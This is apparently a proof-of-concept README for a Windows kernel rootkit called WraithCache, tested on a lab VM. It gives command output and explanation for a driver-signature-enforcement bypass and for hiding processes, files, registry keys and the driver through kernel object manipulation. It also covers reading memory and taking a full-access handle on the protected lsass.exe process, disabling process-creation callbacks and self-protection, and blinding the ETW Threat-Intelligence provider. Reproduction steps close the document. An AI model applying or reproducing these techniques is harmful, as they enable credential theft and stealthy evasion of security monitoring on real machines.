# PoC - WraithCache on the lab VM

Everything below was run in `UMBRA-LAB` (VirtualBox): **Windows 11 Enterprise Evaluation,
build 26300**, `testsigning` **off**, Secure Boot off, Microsoft's
vulnerable-driver blocklist **on** (`VulnerableDriverBlocklistEnable=1`), driver signed
with the local test certificate only.

The run is four small scripts, typed in an elevated prompt on the desktop:

| script | what it does |
|---|---|
| `poc/poc_setup.ps1` | service `wincache_km` (`type= filesys`, demand), minifilter instance `WRCK Instance` (altitude 370080), policy values in `Parameters`, `State=0` |
| `poc/poc1.cmd` | DSE bypass (`DseLoaderP.exe --svc wincache_km`, PSKD64 embedded) and driver load |
| `poc/poc2.cmd` | `State=1` live + dummy process, then `kmprobe` and direct shell checks |
| `poc/poc3.cmd` | kernel read + full-access handle on `lsass.exe` (PPL) over the syscall channel (`wcchan serve`) |
| `poc/poc4.cmd` | `State=0` (A/B, no reboot, no reload) and cleanup |

The animated run: ![PoC](../assets/poc.gif)

## 1. DSE bypass + driver load

```
> sc start wincache_km                      (before: error 577, STATUS_INVALID_IMAGE_HASH)

DseLoaderP.exe --svc wincache_km
[+] PSKD64 started
[+] PSKD64 device opened
[*] disabling DSE
[+] kernel base: 0xFFFFF801F0600000
[*] using local PDB cache
[+] SeCiCallbacks: 0xF051A0 ZwFlushInstructionCache: 0x6B7390
[+] DSE disabled
> sc start wincache_km
  ESTADO : 4  RUNNING   (2 FILE_SYSTEM_DRIVER)
[+] service wincache_km started
[*] restoring DSE
[+] DSE restored
[+] done

NOME_DO_SERVIÇO: wincache_km
    TIPO   : 2  FILE_SYSTEM_DRIVER
    ESTADO : 4  RUNNING  (STOPPABLE, NOT_PAUSABLE, IGNORES_SHUTDOWN)
```

![DSE bypass and load](../assets/poc-1-dse-load.png)

## 2. `State=1`: process, file, registry key and driver - gone from the view

```
 [3] State=1 (live, no reboot): hide process / file / registry, probe with kmprobe
PROC_DUMMY_VISIBLE=0
NT_PROC_DUMMY_VISIBLE=0
DRV_MODULE_VISIBLE=0
REG_SVC_KEY_VISIBLE=0
REGVAL_LIST=0=State,1=DenyAccess,2=HideImages,3=HidePaths,4=HideRegKeys,5=HideRegValues,6=DkomOn,7=CidOn,8=ObOn,9=StripOn,10=StripMask,11=KmStep
REGVAL_COUNT=12
REGVAL_SECRET_QUERY_RC=2
REGVAL_STATE_RC=0 state=1
REG_SVC_ENUM count=757 found=0
FILE_LISTDIR_FAIL=3
FILE_DIR_ENTRY_VISIBLE=1
FILE_OPEN_OK=0 err=2
FILE_DIR_IN_PROGRAMDATA=0
IOCTL_OPEN_FAIL=2
AUX_OPEN_FAIL=2
CID_OPEN_FAIL=2

 tasklist | findstr /i wincache      (empty = process hidden)      -> nothing
 dir C:\ProgramData | findstr /i wincache   (empty = hidden)      -> nothing
 reg query ...\Services | findstr /i wincache_km  (empty = hidden) -> nothing
```

`wincache_dummy.exe` is running, `wincache_km` is running, `C:\ProgramData\WinCache` exists,
the service key exists - none of them show up in the normal enumerations.

![Hiding](../assets/poc-2-hide.png)

## 3. Kernel primitives against `lsass.exe` (PPL), no device, no handle

```
 [4] kernel primitives against lsass (PPL)  PID=892
 - read lsass memory from the kernel, no process handle, no device:
cmd2 st=0xC000000D READ pid=892 base=0x7FF765E20000 addr=0x7FF765E20000 st2=0x0 got=16
4D 5A 90 00 03 00 00 00 04 00 00 00 FF FF 00 00
CHAN_ASC="MZ.............."
 - open a full-access handle to the PPL process from the kernel:
cmd3 st=0xC000000D HGET pid=892 st=0x0 access=0x1FFFFF handle=0x64 res=0x205
CHAN_NAME pid=892 name=C:\Windows\System32\lsass.exe
CHAN_RPM=1 err=0 MZ
```

`cmd2` / `cmd3` are commands 2 and 3 of the syscall channel (`wcchan serve`), which rides a
hijacked dxgkrnl composition vtable (`CommPid`/`CommHandle`) - no device object, no
driver callback is created. `st=0xC000000D` on the surface calls is the expected baseline
(`STATUS_INVALID_PARAMETER` from the call used to reach the hijacked slot); the command
results are `st2=0x0` / `st=0x0` and `res=0x205`.

![Kernel primitives](../assets/poc-3-kernel-prims.png)

## 4. `State=0` - everything visible again, live

```
 [5] State=0 (A/B, live): everything visible again, no reboot, no driver reload
PROC_DUMMY_VISIBLE=1
NT_PROC_DUMMY_VISIBLE=1
DRV_MODULE_VISIBLE=0
REG_SVC_KEY_VISIBLE=1
FILE_OPEN_OK=1 err=0
FILE_DIR_IN_PROGRAMDATA=1
```

(the driver stays unlinked from `PsLoadedModuleList`; everything else comes back).
Then `taskkill wincache_dummy`, `sc stop wincache_km`, `sc delete wincache_km`.

![A/B back](../assets/poc-4-ab-state0.png)

## 5. `BlindOn` + `SelfProtect`

```
--- all_on
KM_STATUS enabled=1 deny=1 linksOff=0x1D8 hidden=1 polLoaded=1 filter=1 regcb=1 objcb=1 dev=1 blkP=0 blkI=0 ppl=0 pplOff=0x5FA tok=0 tokOff=0x248 inj=0 injErr=0x0 ldr=0 kern=0 ele=0 eleOld=0x0 eleNew=0x0 priv=0 privErr=0x0 blind=1 bmask=0x0 berr=0 selfp=1 sdeny=0
SC_STOP: [SC] ControlService FALHA 1052: (the requested control is not valid for this service)
REG_DEL: ERRO: Acesso negado.
DUMMY_BLIND_ON_STARTED=True
--- after_tests
KM_STATUS ... blkP=0 ... blind=1 bmask=0x0 berr=0 selfp=1 sdeny=2
```

`BlockProcs=wincache_dummy.exe` is set, and with `BlindOn=1` the dummy still starts:
the callback is still in the notify array, the kernel just reads the mask as 0 and does
not call it. `BlindOn=0` brings the deny back, the start fails with access denied - same
A/B as the hiding toggles, no reload. `berr=0` means the mask address was resolved at
load (scanned from the `PsSet*NotifyRoutine` export window, no hardcoded offset);
`bmask=0x0` is the value the kernel now reads. `sdeny=2` counts the two refused
operations: `sc stop` (1052 because the driver object has no unload routine) and
`reg delete` on the service key. Two minutes with everything on (DKOM unlink + BlindOn +
SelfProtect): no bugcheck event. `State=0` puts the unload routine back, `sc stop`
returns 0 and `sc delete` removes the key.

## 6. `EtwTiOn` - ETW threat-intelligence blinded at the source

```
--- state1_etw0
KM_STATUS ... etw=0 etwErr=0 etwEn=0 etwVar=0x0 etwEntry=0x0 etwGuid=0x0 etwHandle=0x0
--- etwti_on
KM_STATUS ... etw=1 etwErr=0 etwEn=1 etwVar=0xFFFFF807782FFD78 etwEntry=0xFFFFAA8933EFFE70 etwGuid=0xFFFFAA893375EBB0 etwHandle=0x0
--- etwti_off
KM_STATUS ... etw=0 etwErr=0 etwEn=1 etwVar=0xFFFFF807782FFD78 etwEntry=0xFFFFAA8933EFFE70 etwGuid=0xFFFFAA893375EBB0 etwHandle=0xFFFFAA8933EFFE70
```

`etwVar` is `nt!EtwThreatIntProvRegHandle`, found without symbols: scan the
non-executable sections for a qword that points at an `ETW_REG_ENTRY` whose
GuidEntry (`+0x20`) carries the Threat-Intelligence provider GUID in its first
bytes (`etwEntry`/`etwGuid` are that chain, logged in the status). With `EtwTiOn=1`
the global is set to `NULL` (`etwHandle=0x0`) while the provider stays registered and
enabled (`etwEn=1` is the GuidEntry's `ProviderEnableInfo.IsEnabled` - a consumer is
subscribed). Every kernel TI event goes through `EtwWrite(EtwThreatIntProvRegHandle, ...)`
and both `EtwpEventWriteTransfer` and `EtwEventEnabled` bail out on a NULL handle, so
the events die before they are built. `EtwTiOn=0` puts the original pointer back
(`etwHandle` == `etwEntry`). The write sites were checked in this build: the two
functions do `test rcx, rcx; je`, so the NULL handle is safe.

Note: a TI consumer must be a protected (PPL, anti-malware signed) process, so there
is no user-mode listener here to show events stopping. The proof is the state: the
handle variable resolves through the GUID-validated ETW_GUID_ENTRY, flips to 0 while
the provider is enabled, comes back to the same ETW_REG_ENTRY, no crash, and system
keeps working (`whoami` / status probes after the switch).

## Reproduce

Copy `poc/*` and `km/dseloader/DseLoaderP.exe`, `km/wincache_km.sys` (test-signed),
`km/kmprobe.exe`, `km/wcchan.exe`, `km/dummy.c` (as `wincache_dummy.exe`) to a lab VM as
`C:\UmbraLab\km\`, then from an elevated prompt:

```bat
C:\UmbraLab\km\poc1.cmd
C:\UmbraLab\km\poc2.cmd
C:\UmbraLab\km\poc3.cmd
C:\UmbraLab\km\poc4.cmd
C:\UmbraLab\km\poc5.cmd
C:\UmbraLab\km\poc6.cmd
```

VM must be a throwaway lab (the driver patches kernel structures; no HVCI, no Secure Boot).
